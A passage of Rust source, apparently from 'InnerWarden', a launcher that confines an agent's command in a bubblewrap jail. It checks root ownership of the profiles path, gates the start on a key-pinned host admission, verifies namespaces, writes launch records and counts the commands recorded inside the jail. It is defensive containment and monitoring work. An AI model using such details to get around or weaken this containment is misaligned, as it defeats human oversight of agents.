                .collect();
        chain.reverse();
        chain
    }

    /// What the launcher does about the system profiles file before a jail.
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub enum ProfilesChain {
        /// A plain jail on a host without the file: nothing is checked and
        /// nothing handed in, the jail is today's.
        NotAsked,
        /// The way to the file is root's alone; `file`: the file is there.
        Proven { file: bool },
        /// The launch stops, with this sentence.
        Refused(String),
    }

    impl ProfilesChain {
        /// A jail with no record gets the marker: the file is there and the
        /// way to it was proven.
        pub fn marks(&self) -> bool {
            matches!(self, ProfilesChain::Proven { file: true })
        }
    }

    /// PURE. What the launcher does about the way to the system profiles file
    /// ([`system_profiles_chain`], read on the host). An identified launch
    /// always checks it; a plain one only where the file is there (an entry
    /// that could not be inspected counts as there), so without the file a
    /// plain jail is what it always was.
    pub fn profiles_chain(identity: bool, chain: &[(PathBuf, HostEntry)]) -> ProfilesChain {
        let file = !matches!(chain.last(), None | Some((_, HostEntry::Absent)));
        if !identity && !file {
            return ProfilesChain::NotAsked;
        }
        match system_profiles_refusal(chain) {
            Some(why) => ProfilesChain::Refused(why),
            None => ProfilesChain::Proven { file },
        }
    }

    /// PURE. The one sentence that refuses a launch when the way
    /// to the system profiles file is not root's alone, or `None`. `chain` is
    /// each entry from `/` down to the file ([`system_profiles_chain`]). The
    /// walk ends at the first entry that is absent: only the owner of the
    /// folder above can make it, and that folder was root's.
    pub fn system_profiles_refusal(chain: &[(PathBuf, HostEntry)]) -> Option<String> {
        let last = chain.len().checked_sub(1)?;
        for (index, (path, entry)) in chain.iter().enumerate() {
            let path = path.display();
            let what = match *entry {
                HostEntry::Absent => return None,
                HostEntry::Unreadable => format!("{path} could not be inspected"),
                HostEntry::Found {
                    symlink: true, uid, ..
                } => {
                    format!("{path} is a symbolic link (owned by uid {uid})")
                }
                HostEntry::Found { uid, .. } if uid != 0 => {
                    format!("{path} is owned by uid {uid}, not root")
                }
                HostEntry::Found { mode, uid, .. } if mode & 0o022 != 0 => {
                    format!("{path} (owned by uid {uid}) can be written by its group or by others")
                }
                HostEntry::Found { file, uid, .. } if index == last && !file => {
                    format!("{path} (owned by uid {uid}) is not a regular file")
                }
                HostEntry::Found { dir, uid, .. } if index < last && !dir => {
                    format!("{path} (owned by uid {uid}) is not a folder")
                }
                HostEntry::Found { .. } => continue,
            };
            return Some(format!(
                "innerwarden contain: {what}, and a jail reads this host's agent profiles \
                 through it, so nothing was started."
            ));
        }
        None
    }

    /// The program and arguments that start the jail. Without a scope it is
    /// bwrap and the plan's arguments, untouched.
    pub fn launch_argv(
        bwrap: &Path,
        bwrap_args: &[String],
        scope: &ScopePlan,
    ) -> (PathBuf, Vec<String>) {
        match scope {
            ScopePlan::None(_) => (bwrap.to_path_buf(), bwrap_args.to_vec()),
            ScopePlan::User {
                systemd_run,
                unit,
                no_expand,
            } => {
                let mut args: Vec<String> = ["--user", "--scope", "--quiet", "--unit"]
                    .iter()
                    .map(|s| s.to_string())
                    .collect();
                args.push(unit.clone());
                if *no_expand {
                    args.push("--expand-environment=no".to_string());
                }
                args.push("--".to_string());
                args.push(bwrap.to_string_lossy().into_owned());
                args.extend(bwrap_args.iter().cloned());
                (systemd_run.clone(), args)
            }
        }
    }

    /// PURE. The parent pid in a `/proc/<pid>/stat` line: the field after
    /// the state, read after the last `)` (the command name may hold any
    /// byte, a `)` included).
    pub fn parse_parent_pid(stat: &str) -> Option<u32> {
        let (_, rest) = stat.rsplit_once(')')?;
        let mut fields = rest.split_whitespace();
        fields.next()?;
        fields.next()?.parse().ok()
    }

    /// The cgroup in `/proc/<pid>/cgroup`: the unified line `0::<path>`, or on
    /// a hybrid host systemd's own `name=systemd` line. `None` for anything
    /// else, including a path that is not absolute.
    pub fn parse_proc_cgroup(text: &str) -> Option<String> {
        let unified = text.lines().find_map(|l| l.strip_prefix("0::"));
        let named = || {
            text.lines().find_map(|l| {
                let mut parts = l.splitn(3, ':');
                let (_, controllers, path) = (parts.next()?, parts.next()?, parts.next()?);
                (controllers == "name=systemd").then_some(path)
            })
        };
        let path = unified.or_else(named)?.trim_end();
        (path.starts_with('/') && !path.chars().any(char::is_control)).then(|| path.to_string())
    }

    /// The user scope the jail is in, if the kernel's word for its cgroup is
    /// the instance's unit under this user's own manager.
    pub fn user_scope_seen(cgroup: &str, unit: &str, uid: u32) -> Option<Scope> {
        is_user_scope_cgroup(cgroup, unit, uid).then(|| Scope {
            unit: unit.to_string(),
            cgroup_path: cgroup.to_string(),
        })
    }

    /// The system scope the jail is in, if the kernel's word for its cgroup is
    /// exactly the instance's unit under the system slice, which only root
    /// can make.
    pub fn system_scope_seen(cgroup: &str, unit: &str) -> Option<Scope> {
        (cgroup == system_scope_cgroup(unit)).then(|| Scope {
            unit: unit.to_string(),
            cgroup_path: cgroup.to_string(),
        })
    }

    /// What the launcher says, and exits 2 on, when a profile starts the
    /// jail only once the host has admitted it and the host has not.
    pub const NOT_ADMITTED: &str =
        "InnerWarden's host install on this host did not admit this jail, and \
         its profile starts it only when admitted.";

    /// PURE. Whether Active Defence on this host admitted the jail: its
    /// answer, as the launcher believed it (no answer, or one not held to
    /// the host's key, is [`SystemScopeAdmission::NONE`]), says so, and the
    /// kernel shows the jail in its system scope. The answer alone is a
    /// claim; the scope is the fact the admission was made over.
    ///
    /// [`SystemScopeAdmission::NONE`]: innerwarden_agent_guard::identity::SystemScopeAdmission::NONE
    pub fn admitted_here(
        answer: &innerwarden_agent_guard::identity::SystemScopeAdmission,
        system_scope: Option<&Scope>,
    ) -> bool {
        answer.admitted && system_scope.is_some()
    }

    /// PURE. Whether the launcher hands the jail its record and lets the
    /// command start: always, unless the profile starts the jail only when
    /// admitted ([`JailStart::OnlyWhenAdmitted`]); then only when
    /// `admitted` ([`admitted_here`]). A jail it does not start is ended
    /// before the command runs, and the launcher exits 2 ([`NOT_ADMITTED`]).
    ///
    /// [`JailStart::OnlyWhenAdmitted`]: innerwarden_agent_guard::profiles::JailStart::OnlyWhenAdmitted
    pub fn starts(start: innerwarden_agent_guard::profiles::JailStart, admitted: bool) -> bool {
        use innerwarden_agent_guard::profiles::JailStart;
        match start {
            JailStart::Always => true,
            JailStart::OnlyWhenAdmitted => admitted,
        }
    }

    /// PURE. Whether the launcher hands the jail its record and lets its
    /// command start, from what it learned of the jail: for a record it
    /// made, the host's answer and the system scope the kernel showed;
    /// `None` when no record was made ([`starts`] of [`admitted_here`]).
    pub fn launch_starts(
        start: innerwarden_agent_guard::profiles::JailStart,
        made: Option<(
            &innerwarden_agent_guard::identity::SystemScopeAdmission,
            Option<&Scope>,
        )>,
    ) -> bool {
        starts(
            start,
            made.is_some_and(|(answer, scope)| admitted_here(answer, scope)),
        )
    }

    /// PURE. What the launcher reads of the answer to its request for a
    /// system scope held to the host's key: whether the host took it (and,
    /// when not, why, in words a person can act on), and the admission a
    /// `202` says. Any other answer admits nothing.
    pub fn scope_answer(
        result: Result<(u16, Vec<u8>), crate::host_decide_io::NoAnswer>,
    ) -> (
        Result<(), String>,
        innerwarden_agent_guard::identity::SystemScopeAdmission,
    ) {
        use innerwarden_agent_guard::identity::{SystemScopeAdmission, SYSTEM_SCOPE_TAKEN};
        match result {
            Ok((SYSTEM_SCOPE_TAKEN, answer)) => (Ok(()), SystemScopeAdmission::read(&answer)),
            Ok((status, _)) if (200..300).contains(&status) => (Ok(()), SystemScopeAdmission::NONE),
            Ok((status, _)) => (Err(format!("HTTP {status}")), SystemScopeAdmission::NONE),
            Err(why) => (Err(why.to_string()), SystemScopeAdmission::NONE),
        }
    }

    /// Why the launcher could not believe what the host answered about the
    /// jail ([`answer_unbelieved`]).
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub enum Unbelieved {
        /// It holds no key of Active Defence on this host.
        NoKey,
        /// The local agent's address (`url`) is not one a connection is held
        /// to the host's key over.
        Address(String),
    }

    /// PURE. Why the launcher could not believe the host's answer to its
    /// request for a system scope, or `None` when it could: it holds the
    /// host's key (`key_held`) and the local agent's address (`url`, `None`
    /// when the route is off and nothing was asked) is one a connection is
    /// held to it over. Without both, the answer's body is never read and
    /// nothing is admitted.
    pub fn answer_unbelieved(key_held: bool, url: Option<&str>) -> Option<Unbelieved> {
        let url = url?;
        if !key_held {
            return Some(Unbelieved::NoKey);
        }
        (!crate::host_decide_io::pinnable(url)).then(|| Unbelieved::Address(url.to_string()))
    }

    /// PURE. The line the launcher says, before [`NOT_ADMITTED`], when it
    /// could not believe the host's answer.
    pub fn unbelieved_sentence(why: &Unbelieved) -> String {
        match why {
            Unbelieved::NoKey => format!(
                "the host's answer about this jail cannot be believed without its key, and this \
                 launcher holds none ({} is not there, or not root's in folders only root can \
                 write)",
                innerwarden_agent_guard::identity::AGENT_TLS_SPKI_PATH
            ),
            Unbelieved::Address(url) => format!(
                "the host's answer about this jail cannot be believed: it is held to the host's \
                 key only at https://127.0.0.1, and the local agent's address is {url}"
            ),
        }
    }

    /// PURE. What the launcher says after [`NOT_ADMITTED`]: what to check,
    /// and which file makes the jail wait for the host (`files`, by path;
    /// both places when it could not tell). `unbelieved`: the launcher
    /// could not believe the host's answer ([`answer_unbelieved`]), so
    /// what to check is its key or the agent's address, not whether Active
    /// Defence runs.
    pub fn not_admitted_remedy(files: &[String], unbelieved: Option<&Unbelieved>) -> String {
        let place = if files.is_empty() {
            format!(
                "{} or ~/{}",
                innerwarden_agent_guard::profiles::SYSTEM_PROFILES_PATH,
                innerwarden_agent_guard::profiles::USER_PROFILES_PATH
            )
        } else {
            files.join(" and ")
        };
        let check = match unbelieved {
            None => "Check that InnerWarden's host install is running (systemctl status innerwarden-agent)"
                .to_string(),
            Some(Unbelieved::NoKey) => format!(
                "Check that InnerWarden's host install on this host publishes its key at {}, root's, in \
                 folders only root can write (an older one does not)",
                innerwarden_agent_guard::identity::AGENT_TLS_SPKI_PATH
            ),
            Some(Unbelieved::Address(_)) => format!(
                "Unset {}, or point it at https://127.0.0.1",
                crate::agent_report::AGENT_URL_VAR
            ),
        };
        format!(
            "{check}, then try again. The jail waits for it because of start = \
             \"only_when_admitted\" in {place}."
        )
    }

    /// The verb the jail's command starts through under a profile that
    /// starts the jail only once the host admitted it ([`gated_child`]).
    pub const GATE_VERB: &str = "contain-gate";

    /// What the gate says, and exits 2 on, when the jail holds no record of
    /// its admission.
    pub const GATE_REFUSED: &str = "this jail holds no record that the host admitted it, so \
         its command does not start.";

    /// PURE. The instance whose record the jail must hold before its command
    /// starts: only under a profile that starts the jail once the host
    /// admitted it ([`JailStart::OnlyWhenAdmitted`]).
    ///
    /// [`JailStart::OnlyWhenAdmitted`]: innerwarden_agent_guard::profiles::JailStart::OnlyWhenAdmitted
    pub fn gate_for(
        start: innerwarden_agent_guard::profiles::JailStart,
        instance_id: &str,
    ) -> Option<String> {
        (start == innerwarden_agent_guard::profiles::JailStart::OnlyWhenAdmitted)
            .then(|| instance_id.to_string())
    }

    /// PURE. The jail's command line through the gate: the launcher's own
    /// binary, bound read-only in the jail, starts the command only when
    /// the jail holds a record naming this instance ([`gate_opens`]). The
    /// launcher hands the record in only after the host admitted the jail,
    /// so a launcher that ends the jail, or dies (killed, Ctrl-C, the OOM
    /// killer) before the host answered, leaves an empty record, and the
    /// command never starts.
    pub fn gated_child(iw_binary: &Path, instance_id: &str, child: &[String]) -> Vec<String> {
        let mut argv = vec![
            iw_binary.to_string_lossy().into_owned(),
            GATE_VERB.to_string(),
            "--instance".to_string(),
            instance_id.to_string(),
            "--".to_string(),
        ];
        argv.extend(child.iter().cloned());
        argv
    }

    /// The verb the jail's command starts through when no gate waits for an
    /// admission ([`exec_child`]). The gate does the same before it opens.
    pub const EXEC_VERB: &str = "contain-exec";

    /// PURE. The jail's command line through the launcher's own binary,
    /// bound read-only in the jail: it closes the abstract unix sockets made
    /// outside the jail to the command (Landlock, [`crate::jail_scope`]) and
    /// replaces itself with it. The jail shares the host's network
    /// namespace, where those sockets live, an X server's among them.
    pub fn exec_child(iw_binary: &Path, child: &[String]) -> Vec<String> {
        let mut argv = vec![
            iw_binary.to_string_lossy().into_owned(),
            EXEC_VERB.to_string(),
            "--".to_string(),
        ];
        argv.extend(child.iter().cloned());
        argv
    }

    /// PURE. The exec verb's arguments, `-- <command...>`: the command, or
    /// `None` for anything else.
    pub fn parse_exec_args(args: &[String]) -> Option<&[String]> {
        match args {
            [end, command @ ..] if end == "--" && !command.is_empty() => Some(command),
            _ => None,
        }
    }

    /// PURE. The gate's arguments, `--instance <id> -- <command...>`: the
    /// instance and the command, or `None` for anything else.
    pub fn parse_gate_args(args: &[String]) -> Option<(&str, &[String])> {
        match args {
            [flag, instance, end, command @ ..]
                if flag == "--instance" && end == "--" && !instance.is_empty() =>
            {
                (!command.is_empty()).then_some((instance.as_str(), command))
            }
            _ => None,
        }
    }

    /// PURE. Whether the gate starts the command: the record the jail holds
    /// reads as a launch record of this build and names `instance_id`. An
    /// empty record is the launcher's word that the host did not admit the
    /// jail, or that the launcher is gone.
    pub fn gate_opens(record: &[u8], instance_id: &str) -> bool {
        innerwarden_agent_guard::identity::parse_launch_record(record)
            .is_ok_and(|record| record.instance_id == instance_id)
    }

    /// PURE. The processes to end with a jail whose command must not run,
    /// in order: the jail's first process as bwrap reported it
    /// (`reported`), then those `/proc` lists as bwrap's (`listed`), each
    /// once and only while its parent is still `bwrap`. The reported one
    /// does not depend on the kernel listing children
    /// (`CONFIG_PROC_CHILDREN`), which a kernel built without
    /// `CHECKPOINT_RESTORE` does not.
    pub fn jail_processes_to_end(
        bwrap: u32,
        reported: Option<u32>,
        listed: &[u32],
        parent_of: impl Fn(u32) -> Option<u32>,
    ) -> Vec<u32> {
        let mut out = Vec::new();
        for pid in reported.into_iter().chain(listed.iter().copied()) {
            if !out.contains(&pid) && parent_of(pid) == Some(bwrap) {
                out.push(pid);
            }
        }
        out
    }

    /// PURE. The file `/etc/resolv.conf` names when it is a link into
    /// `/run` (`link` is what the link holds, as `readlink` reads it): the
    /// path it names, made absolute against `/etc` with its `.` and `..`
    /// steps worked out, when that is below `/run`. `None` for any other
    /// target: the jail's `/run` is empty, and only a file there would be
    /// lost.
    pub fn resolv_conf_target(link: &Path) -> Option<PathBuf> {
        use std::path::Component;
        let mut out = PathBuf::from("/");
        let joined = Path::new("/etc").join(link);
        for component in joined.components() {
            match component {
                Component::RootDir | Component::CurDir => {}
                Component::ParentDir => {
                    out.pop();
                }
                Component::Normal(name) => out.push(name),
                Component::Prefix(_) => return None,
            }
        }
        (out.starts_with("/run") && out != Path::new("/run")).then_some(out)
    }

    /// The folders under `/run` that hold a resolver file and nothing but
    /// resolver data: bound whole, so a file the resolver writes anew (by
    /// rename, as resolvconf does) reaches a running jail. Bound only while
    /// they hold no socket ([`resolv_conf_bind`]).
    pub const RESOLVER_ONLY_FOLDERS: &[&str] = &["/run/resolvconf"];

    /// PURE. What the jail binds read-only for the resolver file `target`
    /// ([`resolv_conf_target`]): its folder, where that is one of
    /// [`RESOLVER_ONLY_FOLDERS`] and `holds_sockets` says it holds no socket,
    /// so the jail follows the host's file when it is replaced; otherwise the
    /// file alone. A file bind keeps the file the jail started with: a
    /// resolver that replaces it (systemd-resolved, NetworkManager, whose
    /// folders hold sockets or connection files the jail must not see)
    /// leaves the jail with the names it had until the agent is restarted.
    pub fn resolv_conf_bind(target: &Path, holds_sockets: impl Fn(&Path) -> bool) -> PathBuf {
        match target.parent() {
            Some(folder)
                if RESOLVER_ONLY_FOLDERS
                    .iter()
                    .any(|only| folder == Path::new(only))
                    && !holds_sockets(folder) =>
            {
                folder.to_path_buf()
            }
            _ => target.to_path_buf(),
        }
    }

    /// What bwrap reports through `--info-fd`. Fields it adds later are ignored.
    #[derive(Debug, Clone, PartialEq, Eq)]
    pub struct InfoFd {
        /// The jail's first process, as a pid in the launcher's namespace.
        pub child_pid: u32,
        /// bwrap's own word for the jail's PID namespace inode, if it gave one.
        pub pid_namespace: Option<u64>,
        /// bwrap's own word for the jail's mount namespace inode, if it gave one.
        pub mnt_namespace: Option<u64>,
    }

    #[derive(Debug, Clone, PartialEq, Eq)]
    pub enum InfoError {
        Empty,
        TooLarge,
        Malformed(String),
        /// No `child-pid`, or zero, or more than a pid can be.
        NoChildPid,
    }

    impl std::fmt::Display for InfoError {
        fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
            match self {
                InfoError::Empty => write!(f, "bwrap reported nothing on the info descriptor"),
                InfoError::TooLarge => {
                    write!(f, "bwrap's info is larger than {MAX_INFO_BYTES} bytes")
                }
                InfoError::Malformed(why) => write!(f, "bwrap's info is not JSON: {why}"),
                InfoError::NoChildPid => write!(f, "bwrap's info has no usable child-pid"),
            }
        }
    }

    /// Parse the JSON bwrap writes to `--info-fd`, for example
    /// `{"child-pid": 2778, "mnt-namespace": 4026532218, "pid-namespace": 4026532220}`.
    pub fn parse_info_fd(bytes: &[u8]) -> Result<InfoFd, InfoError> {
        if bytes.iter().all(u8::is_ascii_whitespace) {
            return Err(InfoError::Empty);
        }
        if bytes.len() > MAX_INFO_BYTES {
            return Err(InfoError::TooLarge);
        }
        #[derive(Deserialize)]
        struct Wire {
            #[serde(rename = "child-pid")]
            child_pid: Option<u64>,
            #[serde(rename = "pid-namespace")]
            pid_namespace: Option<u64>,
            #[serde(rename = "mnt-namespace")]
            mnt_namespace: Option<u64>,
        }
        let wire: Wire =
            serde_json::from_slice(bytes).map_err(|e| InfoError::Malformed(e.to_string()))?;
        let child_pid = wire
            .child_pid
            .and_then(|p| u32::try_from(p).ok())
            .filter(|p| *p != 0)
            .ok_or(InfoError::NoChildPid)?;
        Ok(InfoFd {
            child_pid,
            pid_namespace: wire.pid_namespace,
            mnt_namespace: wire.mnt_namespace,
        })
    }

    /// Field 22 of `/proc/<pid>/stat` (start time in clock ticks since boot).
    /// The process name in field 2 is in parentheses and may hold spaces and
    /// parentheses, so the fields are counted from the LAST `)`.
    pub fn parse_start_ticks(stat: &str) -> Option<u64> {
        let after_name = &stat[stat.rfind(')')? + 1..];
        // after_name starts at field 3 (state); field 22 is its 20th token.
        after_name.split_ascii_whitespace().nth(19)?.parse().ok()
    }

    /// The inode in a namespace link such as `pid:[4026532222]`.
    pub fn parse_ns_link(link: &str) -> Option<u64> {
        parse_ns_link_of("pid", link)
    }

    /// The inode in a mount namespace link such as `mnt:[4026532218]`.
    pub fn parse_mnt_ns_link(link: &str) -> Option<u64> {
        parse_ns_link_of("mnt", link)
    }

    /// The inode in a `<kind>:[<inode>]` link. Another kind of namespace's
    /// link is not this one.
    fn parse_ns_link_of(kind: &str, link: &str) -> Option<u64> {
        let rest = link
            .trim()
            .strip_prefix(kind)?
            .strip_prefix(":[")?
            .strip_suffix(']')?;
        if rest.is_empty() || !rest.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        rest.parse().ok()
    }

    /// An instance id from 16 random bytes: 32 lowercase hex characters.
    pub fn instance_id_from(bytes: [u8; 16]) -> String {
        bytes.iter().map(|b| format!("{b:02x}")).collect()
    }

    /// The directory that holds the launcher's records:
    /// `$XDG_STATE_HOME/innerwarden/instances`, or
    /// `~/.local/state/innerwarden/instances` when the variable is unset, empty
    /// or not a plain absolute path (the XDG rule: a relative value is
    /// ignored). A value with a `..` in it is ignored too: the jail covers
    /// and pins the records folder by its spelling, and a folder above it
    /// spelled through `..` (`~/.local/state/../..`, the home itself) would
    /// be bound read-write over the jail's empty home. The value is taken
    /// as its plain steps, so `/var/./state` is `/var/state`.
    pub fn records_dir(xdg_state_home: Option<&str>, home: &Path) -> PathBuf {
        use std::path::Component;
        let plain = |dir: &Path| {
            dir.is_absolute()
                && dir
                    .components()
                    .all(|step| matches!(step, Component::RootDir | Component::Normal(_)))
        };
        match xdg_state_home.map(Path::new) {
            Some(dir) if plain(dir) => dir
                .components()
                .collect::<PathBuf>()
                .join(LAUNCHER_RECORD_DIR),
            _ => home.join(".local/state").join(LAUNCHER_RECORD_DIR),
        }
    }

    /// Where one record lives, or `None` for an id that is not an id.
    pub fn record_path(dir: &Path, instance_id: &str) -> Option<PathBuf> {
        Some(dir.join(instance_record_file(instance_id)?))
    }

    /// The name of the file, beside an instance's record, that holds the
    /// absolute path of its project: `<instance id>.project`, or `None` for
    /// an id that is not an id.
    ///
    /// It lives only in the launcher's records directory, never in the jail:
    /// the record shown inside the jail names the project by its folder name
    /// alone. The local dashboard reads it to find the graph the jail's hook
    /// writes (`<project>/.innerwarden/graph.json`).
    pub fn project_path_file(instance_id: &str) -> Option<String> {
        is_instance_id(instance_id).then(|| format!("{instance_id}.project"))
    }

    /// The longest project path a `.project` file may hold.
    pub const MAX_PROJECT_PATH_BYTES: usize = 4096;

    /// The project path a `.project` file holds, or `None` unless it is one
    /// line of UTF-8 naming an absolute path, bounded, with no control
    /// character, no `.` or `..` step, whose folder name is `project` (the
    /// record's own label): a file copied from another instance's record
    /// names another folder and is not taken.
    pub fn parse_project_path(bytes: &[u8], project: &str) -> Option<PathBuf> {
        let text = std::str::from_utf8(bytes).ok()?;
        let text = text.strip_suffix('\n').unwrap_or(text);
        if text.is_empty()
            || text.len() > MAX_PROJECT_PATH_BYTES
            || !text.starts_with('/')
            || text.chars().any(char::is_control)
        {
            return None;
        }
        // Read step by step on the text: `Path::components` would drop a `.`
        // step and an empty one before they could be refused.
        let plain = text[1..]
            .split('/')
            .all(|step| !step.is_empty() && step != "." && step != "..");
        let path = Path::new(text);
        (plain && path.file_name().and_then(|n| n.to_str()) == Some(project))
            .then(|| path.to_path_buf())
    }

    pub fn launch_mode(mode: &Mode) -> LaunchMode {
        match mode {
            Mode::Monitor => LaunchMode::Monitor,
            Mode::Enforce => LaunchMode::Enforce,
            Mode::BlockReview => LaunchMode::BlockReview,
        }
    }

    /// Every fact the record is made from, all read by the caller.
    #[derive(Debug, Clone)]
    pub struct LaunchFacts<'a> {
        pub instance_id: String,
        pub agent_type: &'a str,
        pub launcher_path: &'a Path,
        pub launcher_version: &'a str,
        /// The launcher binary is a file only root can replace: the answer of
        /// `contain_io::backend_trusted`, the one definition of a trusted file.
        pub launcher_root_owned: bool,
        pub uid: u32,
        /// The project directory; only its last component is recorded.
        pub project: &'a Path,
        pub mode: &'a Mode,
        pub started_at: DateTime<Utc>,
        pub info: InfoFd,
        /// `/proc/<child-pid>/stat` field 22, read by the launcher.
        pub start_ticks: u64,
        /// `/proc/<child-pid>/ns/pid`, read by the launcher.
        pub pid_ns: u64,
        /// `/proc/<child-pid>/ns/mnt`, read by the launcher.
        pub mnt_ns: u64,
        /// `/proc/self/ns/mnt` of the launcher, `None` if it could not be read.
        pub launcher_mnt_ns: Option<u64>,
        /// The scopes the kernel showed the jail in ([`user_scope_seen`],
        /// [`system_scope_seen`]); empty for none.
        pub scope: Scopes,
        /// The jail was started with user namespaces closed
        /// (`JailInputs::close_userns`). Writes schema 2; `false` writes the
        /// record an earlier build wrote.
        pub userns_closed: bool,
    }

    #[derive(Debug, Clone, PartialEq, Eq)]
    pub enum AssembleError {
        /// The jail process shares the launcher's own PID namespace, so there
        /// is no boundary to record.
        NoPidNamespace,
        /// bwrap and the host disagree about the jail's namespace.
        NamespaceDisagrees,
        /// The jail process has no mount namespace of its own, or it could not
        /// be told apart from the launcher's.
        NoMountNamespace,
        /// bwrap and the host disagree about the jail's mount namespace.
        MountNamespaceDisagrees,
        /// The launcher path is not valid UTF-8.
        LauncherPathNotUtf8,
        /// The project has no folder name to record.
        NoProjectName,
        /// A value is outside what its record field may hold.
        Record(RecordError),
    }

    impl std::fmt::Display for AssembleError {
        fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
            match self {
                AssembleError::NoPidNamespace => {
                    write!(f, "the jail process is in the launcher's own PID namespace")
                }
                AssembleError::NamespaceDisagrees => {
                    write!(
                        f,
                        "bwrap and the host disagree about the jail's PID namespace"
                    )
                }
                AssembleError::NoMountNamespace => {
                    write!(f, "the jail process is not in a mount namespace of its own")
                }
                AssembleError::MountNamespaceDisagrees => write!(
                    f,
                    "bwrap and the host disagree about the jail's mount namespace"
                ),
                AssembleError::LauncherPathNotUtf8 => write!(f, "the launcher path is not UTF-8"),
                AssembleError::NoProjectName => write!(f, "the project has no folder name"),
                AssembleError::Record(e) => write!(f, "{e}"),
            }
        }
    }

    /// Put the delivered facts into a record, or say why they make none.
    ///
    /// A record is never produced for a jail that has no PID namespace of its
    /// own: writing one would claim a boundary that is not there.
    pub fn assemble_record(facts: LaunchFacts<'_>) -> Result<LaunchRecord, AssembleError> {
        if facts.pid_ns == 0 || facts.pid_ns == INITIAL_PID_NS_INODE {
            return Err(AssembleError::NoPidNamespace);
        }
        if facts
            .info
            .pid_namespace
            .is_some_and(|ns| ns != facts.pid_ns)
        {
            return Err(AssembleError::NamespaceDisagrees);
        }
        // The launcher's own mount namespace must be known to be another one:
        // otherwise the jail's root is the launcher's filesystem, not one it
        // built.
        if facts.mnt_ns == 0 || facts.launcher_mnt_ns.is_none_or(|own| own == facts.mnt_ns) {
            return Err(AssembleError::NoMountNamespace);
        }
        if facts
            .info
            .mnt_namespace
            .is_some_and(|ns| ns != facts.mnt_ns)
        {
            return Err(AssembleError::MountNamespaceDisagrees);
        }
        let launcher_path = facts
            .launcher_path
            .to_str()
            .ok_or(AssembleError::LauncherPathNotUtf8)?
            .to_string();
        let project = facts
            .project
            .file_name()
            .and_then(|n| n.to_str())
            .ok_or(AssembleError::NoProjectName)?
            .to_string();
        let record = LaunchRecord {
            // The newest schema only when the record needs what it added.
            schema: if facts.userns_closed {
                LAUNCH_SCHEMA
            } else {
                LAUNCH_SCHEMA_V1
            },
            instance_id: facts.instance_id,
            agent_type: facts.agent_type.to_string(),
            launcher: Launcher {
                path: launcher_path,
                version: facts.launcher_version.to_string(),
                root_owned: facts.launcher_root_owned,
            },
            uid: facts.uid,
            project,
            mode: launch_mode(facts.mode),
            started_at: facts.started_at,
            jail: Jail {
                backend: JailBackend::Bwrap,
                pid: facts.info.child_pid,
                start_ticks: facts.start_ticks,
                pid_ns: facts.pid_ns,
                mnt_ns: facts.mnt_ns,
                userns_closed: facts.userns_closed.then_some(true),
            },
            scope: (!facts.scope.is_empty()).then_some(facts.scope),
        };
        record.validate().map_err(AssembleError::Record)?;
        Ok(record)
    }

    // -- after the jail: what its hook screened ------------------------------
    //
    // The hook inside the jail writes its graph into the project, which the
    // agent can write too, so everything read from it is the jail's own word.
    // The launcher reads it only once the jail has ended: the jail's PID
    // namespace is gone then, so no process of the jail is left to change the
    // file while it is read. It counts, and sends counts; it copies nothing,
    // and it never writes the host's shared graph.

    /// The most bytes of the jail's graph read: the cap every writer of a
    /// graph prunes to.
    pub const MAX_JAIL_GRAPH_BYTES: u64 = innerwarden_graph::Graph::MAX_BYTES as u64;

    /// One entry on the way to the jail's graph, described without following
    /// a link.
    #[derive(Debug, Clone, Copy, PartialEq, Eq)]
    pub struct GraphEntry {
        pub symlink: bool,
        pub dir: bool,
        pub regular: bool,
        pub uid: u32,
        pub len: u64,
    }

    /// What the launcher found where the jail's hook keeps its graph.
    #[derive(Debug, Clone, PartialEq)]
    pub enum JailGraph {
        Absent,
        /// There, and refused, with a stable reason code.
        Unreadable(&'static str),
        Read(innerwarden_graph::Graph),
    }

    /// The project's graph folder may be read only if it is a real folder of
    /// the launching user: a link there could aim the read at another file.
    pub fn vet_jail_graph_dir(entry: &GraphEntry, uid: u32) -> Result<(), &'static str> {
        if entry.symlink {
            return Err("graph_dir_is_a_symlink");
        }
        if !entry.dir {
            return Err("graph_dir_not_a_directory");
        }
        if entry.uid != uid {
            return Err("graph_dir_not_owned");
        }
        Ok(())
    }

    /// The graph file, as opened (no link followed): a regular file of the
    /// launching user, no larger than a graph can be.
    pub fn vet_jail_graph_file(entry: &GraphEntry, uid: u32) -> Result<(), &'static str> {
        if entry.symlink || !entry.regular {
            return Err("graph_not_a_regular_file");
        }
        if entry.uid != uid {
            return Err("graph_not_owned");
        }
        if entry.len > MAX_JAIL_GRAPH_BYTES {
            return Err("graph_too_large");
        }
        Ok(())
    }

    /// The graph in `bytes`. An empty file is an empty graph; anything that
    /// is not a graph is refused, never read as zero.
    pub fn parse_jail_graph(bytes: &[u8]) -> JailGraph {
        if bytes.len() as u64 > MAX_JAIL_GRAPH_BYTES {
            return JailGraph::Unreadable("graph_too_large");
        }
        if bytes.iter().all(u8::is_ascii_whitespace) {
            return JailGraph::Read(innerwarden_graph::Graph::default());
        }
        std::str::from_utf8(bytes)
            .ok()
            .and_then(|json| innerwarden_graph::Graph::from_json(json).ok())
            .map(JailGraph::Read)
            .unwrap_or(JailGraph::Unreadable("graph_malformed"))
    }

    /// The commands of this instance in the jail's graph, and the newest.
    ///
    /// A command counts when it was recorded inside the launch window and is
    /// this instance's: it carries this instance's `instance_id`, or it
    /// carries none and the jail's session ran it. A command labelled with
    /// another instance never counts, and neither does one with no time.
    pub fn count_contained_run(
        graph: &innerwarden_graph::Graph,
        instance_id: &str,
        started_ms: u64,
        ended_ms: u64,
    ) -> (u32, Option<u64>) {
        let session = format!("session:{}", super::JAIL_SESSION);
        let ran: std::collections::HashSet<&str> = graph
            .edges
            .iter()
            .filter(|e| e.kind == "ran" && e.from == session)
            .map(|e| e.to.as_str())
            .collect();
        let mut commands: u32 = 0;
        let mut last: Option<u64> = None;
        for node in graph.nodes.iter().filter(|n| n.kind == "command") {
            let ours = match node.attrs.get("instance_id") {
                Some(labelled) => labelled == instance_id,
                None => ran.contains(node.id.as_str()),
            };
            let Some(at) = node
                .attrs
                .get("recorded_at_ms")
                .and_then(|ms| ms.parse::<u64>().ok())
            else {
                continue;
            };
            if !ours || at < started_ms || at > ended_ms {
                continue;
            }
            commands = commands.saturating_add(1);
            last = Some(last.map_or(at, |l| l.max(at)));
        }
        (commands, last)
    }

